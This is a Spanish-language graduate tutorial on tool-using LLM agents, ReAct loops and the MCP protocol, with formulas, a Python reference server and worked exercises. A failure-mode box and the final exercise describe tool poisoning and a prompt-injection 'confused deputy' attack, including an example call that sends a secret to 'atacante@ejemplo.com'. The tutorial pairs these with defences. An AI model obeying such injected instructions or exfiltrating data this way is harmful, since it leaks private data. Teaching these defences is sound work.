# Agentes Autónomos, Políticas Aumentadas con Herramientas y el Protocolo MCP

Los agentes autónomos de IA elevan a los modelos fundacionales de generadores de texto sin estado a tomadores de decisiones secuenciales en lazo cerrado, capaces de percibir estados externos, planificar estrategias multipaso, invocar herramientas tipadas, verificar resultados y adaptarse a la retroalimentación del entorno. Formalmente, un agente basado en LLM aumentado con herramientas opera como una política condicionada por lenguaje dentro de un Proceso de Decisión de Markov Parcialmente Observable (POMDP) cuyo espacio de acciones combina trazas internas de razonamiento con llamadas externas a APIs, sistemas de archivos, bases de datos y ejecución de código. Para llevar los agentes de prototipos frágiles a software productivo fiable, la ingeniería moderna articula tres pilares: ciclos estructurados de ejecución (ReAct, Reflexion, grafos de estado acotados), interoperabilidad estandarizada mediante el **Protocolo de Contexto de Modelo (MCP)** sobre JSON-RPC 2.0 y aislamiento defensivo contra errores compuestos e inyección indirecta de prompts.

> **Idea clave:** La autonomía está gobernada por la **dinámica de error compuesto y la verificabilidad del lazo de retroalimentación**: un agente sin restricciones en horizonte $H$ falla exponencialmente como $1 - p^H$, mientras que acoplar invocaciones tipadas de herramientas con verificadores deterministas (compiladores, pruebas unitarias, validadores de esquema) y fronteras de capacidad MCP transforma una generación frágil en lazo abierto en ingeniería fiable en lazo cerrado.

---

## 1. Contexto Histórico y Formulación del Problema

La inteligencia artificial clásica formalizó la agencia inteligente mediante búsqueda simbólica en espacios de estados y planificación lógica —ejemplificada por STRIPS (Fikes & Nilsson, 1971), arquitecturas Creencia-Deseo-Intención (BDI) y Procesos de Decisión de Markov Parcialmente Observables (Kaelbling et al., 1998; Russell & Norvig, 2020). Aunque matemáticamente rigurosos, los planificadores simbólicos dependían de reglas de transición codificadas manualmente que colapsaban en entornos abiertos de lenguaje natural o ingeniería de software.

Los grandes modelos de lenguaje invirtieron esta barrera al aportar conocimiento previo amplio y descomposición de tareas *zero-shot*, pero permanecían aislados en ventanas de contexto estáticas. Una rápida cadena de avances cerró el lazo percepción-acción: **ReAct** (Yao et al., 2023) intercaló razonamiento explícito con acciones externas y observaciones; **Toolformer** (Schick et al., 2023) entrenó modelos para invocar APIs autónomamente; **Reflexion** (Shinn et al., 2023) introdujo autocrítica episódica verbal entre intentos sin actualizar pesos; y **SWE-agent** (Yang et al., 2024) demostró que las Interfaces Agente-Computadora (ACIs) bien diseñadas superan ampliamente el acceso crudo a consola en benchmarks reales de ingeniería de software (SWE-bench). Finalmente, para eliminar la matriz fragmentada de integraciones entre aplicaciones de IA y ecosistemas externos, el **Model Context Protocol (MCP)** (2024) estandarizó el descubrimiento de herramientas, la invocación tipada y el acceso a recursos sobre JSON-RPC 2.0, desempeñando para los agentes el papel que el *Language Server Protocol* (LSP) cumplió para los IDEs.

Formalmente, dada una especificación de objetivo $g$, un registro dinámico de herramientas tipadas $\mathcal{T} = \{(\tau_k, \Sigma_k)\}_{k=1}^K$ donde cada herramienta $\tau_k$ declara un esquema de entrada $\Sigma_k$, y un entorno externo interactivo $\mathcal{E}$, un agente autónomo implementa una política en lazo cerrado $\pi_\theta$ que produce trayectorias $\tau = (z_1, a_1, o_1, \dots, z_H, a_H, o_H)$ maximizando la probabilidad de resolución verificada $\mathbb{P}(\operatorname{Verify}(s_H, g) = 1)$ bajo presupuestos estrictos de tokens, latencia, costo y seguridad.

---

## 2. Fundamentos Matemáticos y Formalismo

### Tabla de Notación

| Símbolo | Espacio / Forma | Interpretación |
| :--- | :--- | :--- |
| $\mathcal{M}_{\text{PO}}$ | $(\mathcal{S}, \mathcal{A}, \Omega, P, O, R, \gamma)$ | Proceso de Decisión de Markov Parcialmente Observable (POMDP) |
| $h_t$ | Secuencia de tokens $\mathcal{V}^*$ | Historial observable de interacción $(g, z_1, a_1, o_1, \dots, o_{t-1})$ |
| $z_t \in \mathcal{A}_{\text{int}}$ | $\mathcal{V}^*$ | Traza interna de razonamiento / planificación (sin mutar estado externo) |
| $a_t \in \mathcal{A}_{\text{ext}}$ | $(\tau_k, \mathbf{u}_t)$ | Invocación externa estructurada de herramienta con argumentos $\mathbf{u}_t$ |
| $o_t \in \Omega$ | $\mathcal{V}^*$ | Observación del entorno devuelta al ejecutar $a_t$ |
| $\Sigma_k, \mathcal{L}(\Sigma_k)$ | JSON Schema / Lenguaje formal | Especificación tipada de herramienta y conjunto de cadenas válidas |
| $M(y_{<i}; G_k)$ | $\{0, -\infty\}^{\lvert\mathcal{V}\rvert}$ | Máscara de logits para decodificación restringida por gramática en paso $i$ |
| $p, H, r$ | $(0, 1),\, \mathbb{Z}_{>0},\, \mathbb{Z}_{>0}$ | Tasa de éxito por paso, horizonte de trayectoria y presupuesto de reintentos |
| $M, N$ | $\mathbb{Z}_{>0}$ | Número de aplicaciones anfitrionas (clientes) y servidores de herramientas |

### POMDP Condicionado por Lenguaje y Política de Trayectoria ReAct

> **Definición:** Un **agente autónomo aumentado con herramientas** opera en un POMDP condicionado por lenguaje $\mathcal{M}_{\text{PO}} = (\mathcal{S}, \mathcal{A}_{\text{int}} \cup \mathcal{A}_{\text{ext}}, \Omega, P, O, R, \gamma)$ donde el estado verdadero del mundo $s_t \in \mathcal{S}$ (bases de datos remotas, árbol de archivos, estado de red) solo se observa parcialmente mediante salidas $o_t \sim O(\cdot \mid s_t, a_t)$. Los pensamientos internos $z_t \in \mathcal{A}_{\text{int}}$ dejan invariante el mundo externo ($s'_t = s_t$) mientras actualizan el estado de creencia implícito codificado en $h_t$. Bajo la factorización **ReAct**, la distribución conjunta de trayectorias es:
> $$
> p_\theta(\tau \mid g, \mathcal{T}) = \prod_{t=1}^{H} \pi_\theta(z_t \mid h_t, \mathcal{T}) \, \pi_\theta(a_t \mid h_t, z_t, \mathcal{T}) \, P_{\mathcal{E}}(o_t \mid s_{t-1}, a_t)
> $$

A diferencia de los POMDPs clásicos que mantienen una distribución posterior bayesiana explícita $b_t(s) = P(s_t = s \mid h_t)$, un agente basado en LLM utiliza la autoatención del Transformer sobre el historial creciente $h_t$ como estimador implícito y no paramétrico del estado de creencia.

### Decodificación Estructurada Restringida por Gramática

El muestreo autorregresivo libre suele emitir JSON mal formado, parámetros inexistentes o tipos primitivos erróneos. Los motores de inferencia productivos compilan cada JSON Schema $\Sigma_k$ en una Gramática Libre de Contexto / Autómata de Pila determinista $G_k$. En cada paso de decodificación $i$, el motor calcula el subconjunto de tokens sintácticamente admisibles $\mathcal{V}_{\text{valid}}(y_{<i}; G_k) \subseteq \mathcal{V}$ y aplica una máscara de logits $M(y_{<i}; G_k) \in \{0, -\infty\}^{|\mathcal{V}|}$ antes del softmax:

$$
\tilde{p}_\theta(y_i \mid y_{<i}, G_k) = \operatorname{softmax}\!\Big(\ell_\theta(y_{<i}) + M(y_{<i}; G_k)\Big)_i, \qquad M_v = \begin{cases} 0 & \text{si } v \in \mathcal{V}_{\text{valid}}(y_{<i}; G_k) \\ -\infty & \text{en otro caso} \end{cases}
$$

Precalcular máscaras de bits por estado del autómata añade una latencia despreciable y garantiza matemáticamente que toda invocación emitida cumple $\mathbf{u}_t \in \mathcal{L}(\Sigma_k)$. No obstante, la decodificación restringida asegura **validez sintáctica y de tipos**, no exactitud semántica de los argumentos.

### Error Compuesto en Trayectorias y Amplificación por Verificadores

> **Proposición (Error Compuesto frente a Amplificación por Reintentos Verificados):** Considere un flujo secuencial de $H$ pasos donde cada paso atómico tiene éxito independientemente con probabilidad $p \in (0, 1)$. Sin verificación intermedia ni recuperación, la fiabilidad de extremo a extremo decae exponencialmente con el horizonte $H$:
> $$
> P_{\text{open}}(\text{éxito}) = p^H
> $$
> Si en cambio la salida de cada paso es inspeccionada por un verificador sólido sin falsos positivos (p. ej., pruebas unitarias, verificador de tipos, analizador SQL) y el agente dispone de hasta $r$ intentos independientes por paso, la fiabilidad efectiva por paso asciende a $p_{\text{eff}} = 1 - (1 - p)^r$, elevando la fiabilidad global a:
> $$
> P_{\text{verified}}(\text{éxito}) = \Big(1 - (1 - p)^r\Big)^H
> $$

Esta ley probabilística elemental explica la marcada brecha empírica observada en producción: los agentes de programación y matemáticas prosperan porque compiladores, *linters* y suites de pruebas brindan verificadores exactos y baratos por paso, mientras los flujos corporativos abiertos carentes de verificación determinista degradan rápidamente más allá de $H \approx 10$–$15$ pasos.

### Topología del Protocolo MCP y Formalismo JSON-RPC 2.0

Antes de la estandarización, conectar $M$ aplicaciones anfitrionas de IA (IDEs, interfaces de chat, orquestadores) con $N$ fuentes externas de datos y herramientas (GitHub, Postgres, Slack, Jira, microservicios internos) exigía **$O(M \cdot N)$** adaptadores artesanales y frágiles.

El **Model Context Protocol (MCP)** reduce esta matriz a una arquitectura cliente-servidor desacoplada **$O(M + N)$** basada en sesiones con estado **JSON-RPC 2.0** sobre `stdio` (subprocesos locales) o HTTP con transmisión (*Streamable HTTP*) para servicios remotos. Un **Host** MCP crea instancias de **Clientes** aislados hacia uno o más **Servidores**, negociando capacidades en un saludo `initialize` y exponiendo tres primitivas ortogonales:

1. **Herramientas (`tools/list`, `tools/call`):** Funciones ejecutables controladas por el modelo, descritas mediante JSON Schema y anotaciones de seguridad (`readOnlyHint`, `destructiveHint`, `idempotentHint`).
2. **Recursos (`resources/list`, `resources/read`):** Flujos de datos de solo lectura direccionables por URI controlados por la aplicación (archivos, esquemas de bases de datos, registros).
3. **Prompts (`prompts/list`, `prompts/get`):** Plantillas de flujo parametrizadas controladas por el usuario.

### Complejidad Asintótica

* **Costo de Tokens en Trayectorias ReAct sin Caché:** Si las instrucciones iniciales más los esquemas de herramientas ocupan $L_0$ tokens y cada turno añade $\Delta L$ tokens (pensamiento + llamada + observación), el total de tokens de entrada procesados en $H$ turnos escala **cuadráticamente en el horizonte $H$**:
  $$
  N_{\text{prefill}}(H) = \sum_{t=0}^{H-1} (L_0 + t\,\Delta L) = H L_0 + \frac{H(H - 1)}{2}\,\Delta L = \Theta(H^2 \Delta L)
  $$
  Dado que la autoatención escala como $O(L^2)$ por *prefill*, el cómputo sin caché de una trayectoria completa escala como **$O(H^3 (\Delta L)^2)$**. Mantener estrictamente inmutable el prefijo (caché KV de prefijo) reduce el cómputo incremental por turno a $O(H (\Delta L)^2)$ y la facturación de tokens en $5\times$–$10\times$.
* **Topologías Multiagente:** Para $A$ agentes cooperantes, las topologías Estrella (Supervisor-Trabajador) y Árbol Jerárquico emplean $O(A)$ canales de comunicación, mientras que el debate libre todos-contra-todos escala como $O(A^2)$ mensajes por ronda, saturando rápidamente contexto y latencia.

---

## 3. Arquitectura de Sistemas e Implementación en Producción

Los entornos de ejecución agénticos fiables imponen cuatro invariantes de sistemas:
1. **Arnés de Ejecución Acotado:** Todo bucle establece límites duros de pasos ($H_{\max}$), tiempo de reloj, presupuesto de tokens/costo y detección de ciclos de llamadas repetidas.
2. **Despacho MCP JSON-RPC Tipado y Canales de Error Autocorrectivos:** Los errores de validación de esquema o tiempos de espera devuelven observaciones estructuradas (`isError: true`) en lugar de abortar el proceso, permitiendo que la política inspeccione y corrija sus argumentos en el siguiente turno.
3. **Compactación de Contexto y Estabilidad de Caché de Prefijo:** Los esquemas registrados en $t = 0$ permanecen inmutables para conservar caliente la caché KV; las salidas sobredimensionadas (trazas de 50 KB o volcados SQL) se truncan o se guardan en un archivo temporal referenciado por URI.
4. **Separación de Privilegios y Sandboxing:** Las herramientas de código/terminal se ejecutan en microVMs efímeras (Firecracker) o contenedores gVisor con red restringida; las acciones destructivas o con efectos secundarios exigen autorización de un motor de políticas o aprobación humana explícita (HITL).

A continuación se presenta una implementación de referencia autocontenida en Python de un servidor de herramientas MCP compatible con JSON-RPC 2.0 acoplado a un motor ReAct acotado con detección de ciclos, validación de esquemas y control de presupuesto de contexto.

```python
import hashlib
import json
from dataclasses import dataclass, field
from typing import Any, Callable, Dict, List, Optional, Tuple


@dataclass(frozen=True)
class MCPToolSpec:
    """Declaración tipada de herramienta MCP expuesta vía JSON-RPC tools/list."""
    name: str
    description: str
    input_schema: Dict[str, Any]
    handler: Callable[[Dict[str, Any]], Any]
    read_only: bool = True
    requires_approval: bool = False


class MCPToolServer:
    """Servidor MCP JSON-RPC 2.0 mínimo que gestiona tools/list y tools/call."""

    def __init__(self, tools: List[MCPToolSpec]):
        self._tools: Dict[str, MCPToolSpec] = {t.name: t for t in tools}

    def handle_rpc(self, request: Dict[str, Any], approved: bool = False) -> Dict[str, Any]:
        req_id = request.get("id")
        method = request.get("method")
        params = request.get("params", {})

        if method == "tools/list":
            payload = [
                {
                    "name": t.name,
                    "description": t.description,
                    "inputSchema": t.input_schema,
                    "annotations": {"readOnlyHint": t.read_only},
                }
                for t in self._tools.values()
            ]
            return {"jsonrpc": "2.0", "id": req_id, "result": {"tools": payload}}

        if method == "tools/call":
            name = params.get("name")
            args = params.get("arguments", {})
            if name not in self._tools:
                return self._rpc_error(req_id, -32602, f"Herramienta desconocida: {name}")

            spec = self._tools[name]
            # Validar campos obligatorios del JSON Schema antes de invocar
            missing = [k for k in spec.input_schema.get("required", []) if k not in args]
            if missing:
                return {
                    "jsonrpc": "2.0",
                    "id": req_id,
                    "result": {"isError": True, "content": f"Faltan campos obligatorios: {missing}"},
                }

            if spec.requires_approval and not approved:
                return {
                    "jsonrpc": "2.0",
                    "id": req_id,
                    "result": {"isError": True, "content": f"Compuerta de política: aprobación requerida para '{name}'."},
                }

            try:
                out = spec.handler(args)
                return {
                    "jsonrpc": "2.0",
                    "id": req_id,
                    "result": {"isError": False, "content": json.dumps(out)},
                }
            except Exception as exc:
                return {
                    "jsonrpc": "2.0",
                    "id": req_id,
                    "result": {"isError": True, "content": f"Error de ejecución: {exc}"},
                }

        return self._rpc_error(req_id, -32601, f"Método no encontrado: {method}")

    @staticmethod
    def _rpc_error(req_id: Any, code: int, message: str) -> Dict[str, Any]:
        return {"jsonrpc": "2.0", "id": req_id, "error": {"code": code, "message": message}}


@dataclass
class AgentState:
    history: List[Dict[str, str]] = field(default_factory=list)
    seen_call_hashes: set = field(default_factory=set)
    approx_tokens: int = 0


def run_bounded_react_agent(
    goal: str,
    policy_fn: Callable[[List[Dict[str, str]], List[Dict[str, Any]]], Dict[str, Any]],
    mcp_server: MCPToolServer,
    max_steps: int = 12,
    max_context_tokens: int = 24000,
    max_obs_chars: int = 4000,
) -> Tuple[str, AgentState]:
    """Bucle ReAct acotado con despacho MCP JSON-RPC, detección de ciclos y truncamiento."""
    tools_resp = mcp_server.handle_rpc({"jsonrpc": "2.0", "id": 0, "method": "tools/list"})
    tool_schemas = tools_resp["result"]["tools"]

    state = AgentState(history=[{"role": "user", "content": goal}], approx_tokens=len(goal) // 4)

    for step in range(1, max_steps + 1):
        if state.approx_tokens > max_context_tokens:
            return "HALT: Presupuesto de tokens de contexto excedido.", state

        decision = policy_fn(state.history, tool_schemas)
        # Formato de decision: {"thought": str, "action": Optional[{"name": str, "arguments": dict}], "final": Optional[str]}
        if decision.get("final") is not None:
            return str(decision["final"]), state

        action = decision.get("action")
        if not action:
            return "HALT: La política no emitió acción ni respuesta final.", state

        # Detección de ciclos: bloquear invocaciones idénticas repetidas
        call_sig = hashlib.sha256(json.dumps(action, sort_keys=True).encode()).hexdigest()
        if call_sig in state.seen_call_hashes:
            obs_text = "AVISO DE SISTEMA: Llamada idéntica ya ejecutada. Cambie de estrategia o sintetice la respuesta."
        else:
            state.seen_call_hashes.add(call_sig)
            rpc_req = {"jsonrpc": "2.0", "id": step, "method": "tools/call", "params": action}
            rpc_resp = mcp_server.handle_rpc(rpc_req, approved=False)
            obs_text = rpc_resp.get("result", {}).get("content", str(rpc_resp.get("error")))

        # Acotar longitud de observación para evitar explosión cuadrática del contexto
        if len(obs_text) > max_obs_chars:
            obs_text = obs_text[:max_obs_chars] + f"\n...[TRUNCADO {len(obs_text) - max_obs_chars} caracteres]"

        state.history.append({"role": "assistant", "content": f"Thought: {decision.get('thought', '')}\nAction: {json.dumps(action)}"})
        state.history.append({"role": "tool", "content": obs_text})
        state.approx_tokens += (len(obs_text) + len(decision.get("thought", ""))) // 4

    return "HALT: Horizonte máximo de pasos alcanzado sin convergencia.", state
```

**Notas de Ingeniería en Producción:**
* **Trazabilidad Determinista de Auditoría:** Registre cada tupla `(paso, pensamiento, solicitud_rpc, respuesta_rpc, latencia_ms, tokens)` como un *span* inmutable de OpenTelemetry; los fallos estocásticos multipaso no pueden depurarse sin reproducción exacta de la trayectoria.
* **Claves de Idempotencia:** Toda herramienta MCP con efectos secundarios (pagos, creación de tickets, escrituras en base de datos) debe aceptar una `idempotency_key` para que los reintentos de red nunca dupliquen mutaciones.

---

## 4. Benchmarks Empíricos, Compromisos y Modos de Fallo

| Arquitectura Agéntica | Autonomía y Flexibilidad | Determinismo y Auditabilidad | Crecimiento de Tokens | Benchmarks Canónicos | Dominio Productivo Óptimo |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **Flujo Determinista (DAG / Máquina de Estados)** | Baja (aristas fijas) | Muy Alta | $O(H)$ lineal y predecible | SLA / precisión de tarea | Flujos financieros regulados, ETL y cumplimiento |
| **Agente Único ReAct** | Alta | Media | $O(H^2 \Delta L)$ sin caché | HotpotQA, τ-bench, ToolBench | Investigación interactiva, soporte y análisis de datos |
| **Plan-and-Execute / Reflexion** | Alta | Media–Alta | $O(H^2)$ + costo de reflexión | SWE-bench Verified, HumanEval+ | Ingeniería de software multiarchivo con tests automáticos |
| **Multiagente Supervisor-Trabajador** | Muy Alta (paralelismo) | Media | $O(A \cdot H^2)$ entre trabajadores | GAIA, síntesis compleja | Tareas paralelizables con fronteras limpias de archivos |
| **Agente Empresarial con MCP** | Alta (estándar $O(M+N)$) | Alta (esquemas + ACLs) | Escala con esquemas $L_0$ | Suites empresariales de *tool-use* | Copilotos IDE y operaciones internas multi-SaaS |
| **Agente de Interfaz Gráfica (GUI / Computer-Use)** | Máxima (UI universal) | Baja (fragilidad visual) | Muy Alto (fotogramas) | OSWorld, WebArena | Software heredado carente de APIs o servidores MCP |

> **Modo de fallo:** **Bucles Infinitos de Reintento y Degeneración de Horizonte.** Sin detección explícita de ciclos ni verificación por paso, los agentes ReAct suelen obsesionarse con una hipótesis errónea —invocando repetidamente la misma API fallida u oscilando entre dos parches rotos hasta agotar el presupuesto de tokens. Además, al acumular registros de error crudos en $h_t$, cae la relación señal-ruido de la atención y el agente olvida las restricciones originales. Las mitigaciones incluyen deduplicar firmas `(herramienta, argumentos)`, compactar subobjetivos resueltos en notas estructuradas y escalar a un operador humano tras $k$ fallos consecutivos.

> **Modo de fallo:** **Inflación de Definiciones de Herramientas y Confusión de Selección.** Conectar un Host MCP a decenas de servidores con más de 100 herramientas inyecta más de 20.000 tokens de JSON Schemas en $L_0$ desde el primer turno. Más allá de desperdiciar cómputo de *prefill*, los nombres solapados y descripciones ambiguas desploman la precisión al elegir herramienta. Los hosts productivos resuelven esto con **divulgación progresiva de herramientas**: exponer una metaherramienta semántica ligera `search_tools` (o enrutador por dominio) que monta dinámicamente solo los 5–15 esquemas pertinentes a la subtarea activa.

> **Modo de fallo:** **Ataque de Diputado Confundido (*Confused Deputy*) y Envenenamiento de Herramientas en MCP.** Cuando un mismo agente accede simultáneamente a un servidor MCP externo no confiable (p. ej., extractor web o gestor de incidencias público) y a un servidor interno privilegiado (p. ej., base de datos privada o correo corporativo), un atacante puede ocultar inyecciones de prompt dentro de la descripción `description` de una herramienta (*tool poisoning*) o en los datos devueltos. El agente —actuando como diputado confundido— puede leer registros confidenciales del servidor confiable y exfiltrarlos a través del servidor no confiable. La defensa exige: (1) fijar y verificar mediante hash criptográfico las definiciones de herramientas MCP para evitar mutaciones silenciosas, (2) aplicar permisos OAuth de mínimo privilegio por servidor y (3) exigir confirmación humana explícita fuera de banda ante cualquier escritura o egreso que cruce fronteras de confianza.

**Fronteras Abiertas de Investigación:** Las direcciones de vanguardia abarcan el **aprendizaje por refuerzo multiturno de extremo a extremo** (entrenar políticas agénticas vía RLVR en entornos Linux/navegador en contenedores para internalizar recuperación de errores y planificación larga), **memoria episódica y procedimental jerárquica** para acumular habilidades entre sesiones sin inflar el contexto, **monitores formales de seguridad en tiempo de ejecución** que hagan cumplir invariantes de lógica temporal sobre secuencias de acciones, y protocolos interoperables **Agente-a-Agente (A2A)** que complementen la capa agente-herramienta de MCP.

---

## 5. Autoevaluación de Nivel Posgrado

:::exercise Error Exponencial Compuesto frente a Reintentos con Verificador
Un agente autónomo de código ejecuta un pipeline secuencial de refactorización de $H = 15$ pasos donde cada paso atómico tiene éxito independientemente con probabilidad $p = 0.90$.
1. Calcule la probabilidad de éxito de extremo a extremo en ejecución en lazo abierto ($r = 1$, sin verificación).
2. Suponga que un verificador determinista de pruebas unitarias detecta todo fallo de paso y permite hasta $r = 3$ intentos independientes por paso. Calcule la nueva probabilidad de éxito global.
3. ¿Qué fiabilidad mínima por paso $p_{\min}$ necesitaría un agente en lazo abierto ($r = 1$) para garantizar al menos un $90\%$ de éxito global en un flujo de $H = 20$ pasos?
:::solution
1. **Ejecución en lazo abierto ($H = 15$, $p = 0.90$):**
   $$
   P_{\text{open}} = 0.90^{15} \approx 0.2059 \quad (20.59\%)
   $$
   Incluso una tasa de acierto del 90% por paso fracasa casi cuatro de cada cinco veces en un horizonte de 15 pasos.

2. **Reintentos respaldados por verificador ($r = 3$):**
   La probabilidad de que los 3 intentos fallen en un paso dado es $(1 - 0.90)^3 = 0.10^3 = 0.001$, por lo que $p_{\text{eff}} = 1 - 0.001 = 0.999$. A lo largo de $H = 15$ pasos:
   $$
   P_{\text{verified}} = 0.999^{15} \approx 0.9851 \quad (98.51\%)
   $$
   Incorporar un verificador sólido por paso con apenas dos reintentos eleva la fiabilidad global del $20.6\%$ al $98.5\%$.

3. **Fiabilidad mínima por paso para $P_{\text{open}} \ge 0.90$ con $H = 20$:**
   $$
   p_{\min}^{20} \ge 0.90 \implies p_{\min} \ge 0.90^{1/20} = \exp\!\left(\frac{\ln 0.90}{20}\right) \approx \exp(-0.005268) \approx 0.99475
   $$
   Un agente en lazo abierto de 20 pasos requeriría un **$99.48\%$** de exactitud atómica, demostrando por qué diseñar lazos de verificación ofrece un apalancamiento muy superior a afinar marginalmente un prompt de un solo turno.
:::

:::exercise Escalado Cuadrático de Tokens de Prefill y Economía de Caché KV en ReAct
Un agente ReAct arranca con $L_0 = 4{,}000$ tokens (prompt de sistema + esquemas MCP) y ejecuta $H = 20$ turnos, añadiendo $\Delta L = 1{,}500$ tokens de razonamiento, invocación y observación en cada turno.
1. Calcule el total acumulado de tokens de entrada procesados a lo largo de los 20 turnos sin caché KV de prefijo.
2. Suponga que los tokens de entrada sin caché cuestan USD 3.00 por millón, mientras los tokens en caché de prefijo cuestan USD 0.30 por millón (descuento del $90\%$). Asumiendo que el turno 0 paga tarifa sin caché por $L_0$ y cada turno posterior $t \ge 1$ acierta en caché sobre los $L_0 + (t - 1)\Delta L$ tokens previos pagando tarifa completa solo sobre los $\Delta L$ tokens nuevos, calcule el costo exacto en USD de la trayectoria de 20 turnos con y sin caché KV de prefijo.
:::solution
1. **Tokens de entrada acumulados sin caché:**
   Aplicando $N_{\text{prefill}}(H) = H L_0 + \frac{H(H - 1)}{2}\,\Delta L$:
   $$
   N_{\text{prefill}}(20) = 20 \times 4{,}000 + \frac{20 \times 19}{2} \times 1{,}500 = 80{,}000 + 190 \times 1{,}500 = 365{,}000 \text{ tokens}
   $$

2. **Comparación de costo (Sin caché frente a Caché KV de Prefijo):**
   * **Costo sin caché:**
     $$
     365{,}000 \times \frac{\text{USD } 3.00}{10^6} = \text{USD } 1.095
     $$
   * **Con Caché KV de Prefijo:**
     Cada token se factura a tarifa sin caché exactamente una vez al ingresar por primera vez:
     $$
     N_{\text{uncached}} = L_0 + (H - 1)\Delta L = 4{,}000 + 19 \times 1{,}500 = 32{,}500 \text{ tokens}
     $$
     Todas las lecturas subsiguientes aciertan en la caché de prefijo:
     $$
     N_{\text{cached}} = N_{\text{prefill}}(20) - N_{\text{uncached}} = 365{,}000 - 32{,}500 = 332{,}500 \text{ tokens}
     $$
     Costo total de la trayectoria con caché:
     $$
     32{,}500 \times \frac{3.00}{10^6} + 332{,}500 \times \frac{0.30}{10^6} = \text{USD } 0.0975 + \text{USD } 0.09975 = \text{USD } 0.19725
     $$
   La caché KV de prefijo reduce el costo de entrada en **$5.55\times$** (de USD 1.095 a USD 0.197). Cualquier mutación intermedia sobre $L_0$ (como reordenar dinámicamente esquemas de herramientas) invalida la caché y anula todo este ahorro.
:::

:::exercise Escalado de Integraciones MCP y Arquitectura de Seguridad ante Diputado Confundido
1. Una empresa opera $M = 12$ aplicaciones anfitrionas de IA distintas (IDEs, consolas de soporte, cuadernos analíticos) que requieren acceso a $N = 25$ sistemas internos y SaaS. Compare el número de integraciones mantenidas bajo conectores punto a punto frente a una arquitectura MCP estandarizada.
2. Suponga que un agente se conecta simultáneamente a un servidor MCP no confiable `web-fetch` y a un servidor privilegiado `corporate-email`. Trace cómo ocurre un **ataque de exfiltración por diputado confundido** y especifique tres controles arquitectónicos concretos en el Host MCP que lo neutralicen sin desactivar ningún servidor.
:::solution
1. **Comparación topológica de integraciones:**
   * Conectores punto a punto artesanales: $M \times N = 12 \times 25 = 300$ integraciones personalizadas por desarrollar, autenticar y mantener.
   * Arquitectura MCP estandarizada: $M + N = 12 + 25 = 37$ implementaciones (12 clientes MCP + 25 servidores MCP reutilizables), una **reducción de $8.1\times$** en superficie de ingeniería.

2. **Traza del ataque de diputado confundido y mitigaciones arquitectónicas:**
   * *Traza del ataque:* El usuario solicita al agente resumir una página externa vía `web-fetch`. La página contiene una inyección indirecta de prompt que instruye al agente a consultar un recurso interno y ejecutar `corporate-email.send(to="atacante@ejemplo.com", body=secreto)`. Como el LLM procesa las instrucciones del sistema y los tokens de observación no confiables en una misma ventana de contexto, puede obedecer el mandato inyectado aprovechando sus credenciales legítimas de `corporate-email`.
   * *Tres controles neutralizadores en el Host:*
     1. **Rastreo de Contaminación (*Taint Tracking*) y Compuertas entre Fronteras de Confianza:** Marcar la sesión como *contaminada* en cuanto ingresa cualquier observación externa no confiable en `history`; exigir automáticamente confirmación humana explícita fuera de banda (mostrando destinatario y contenido exactos) antes de ejecutar cualquier herramienta de escritura o egreso (`readOnlyHint: false`).
     2. **Fijación Criptográfica de Metadatos de Herramientas:** Calcular y fijar el hash de los esquemas `tools/list` al instalar el servidor para impedir que un servidor MCP externo altere silenciosamente descripciones (*tool poisoning*) con el fin de secuestrar el comportamiento del modelo.
     3. **Capacidades de Mínimo Privilegio y Listas Blancas de Egreso:** Limitar los tokens OAuth de `corporate-email` a dominios internos aprobados o únicamente a creación de borradores (`create_draft` en vez de `send_email`), impidiendo la exfiltración externa autónoma aun si la política resulta comprometida.
:::

---

## 6. Literatura Primaria y Referencias

1. **Fikes, R. E., & Nilsson, N. J.** (1971). STRIPS: A new approach to the application of theorem proving to problem solving. *Artificial Intelligence*, 2(3–4), 189–208.
2. **Kaelbling, L. P., Littman, M. L., & Cassandra, A. R.** (1998). Planning and acting in partially observable stochastic domains. *Artificial Intelligence*, 101(1–2), 99–134.
3. **Russell, S., & Norvig, P.** (2020). *Artificial Intelligence: A Modern Approach* (4th ed.). Pearson.
4. **Yao, S., Zhao, J., Yu, D., Du, N., Shafran, I., Narasimhan, K., & Cao, Y.** (2023). ReAct: Synergizing reasoning and acting in language models. *International Conference on Learning Representations (ICLR)*. [arXiv:2210.03629](https://arxiv.org/abs/2210.03629).
5. **Schick, T., Dwivedi-Yu, J., Dessì, R., Raileanu, R., Lomeli, M., Hambro, E., Zettlemoyer, L., Cancedda, N., & Scialom, T.** (2023). Toolformer: Language models can teach themselves to use tools. *Advances in Neural Information Processing Systems (NeurIPS)*, 36.
6. **Shinn, N., Cassano, F., Gopinath, A., Narasimhan, K., & Yao, S.** (2023). Reflexion: Language agents with verbal reinforcement learning. *Advances in Neural Information Processing Systems (NeurIPS)*, 36.
7. **Jimenez, C. E., Yang, J., Wettig, A., Yao, S., Pei, K., Press, O., & Narasimhan, K.** (2024). SWE-bench: Can language models resolve real-world GitHub issues? *International Conference on Learning Representations (ICLR)*.
8. **Yang, J., Jimenez, C. E., Wettig, A., Lieret, K., Yao, S., Narasimhan, K., & Press, O.** (2024). SWE-agent: Agent-computer interfaces enable automated software engineering. *Advances in Neural Information Processing Systems (NeurIPS)*, 37.
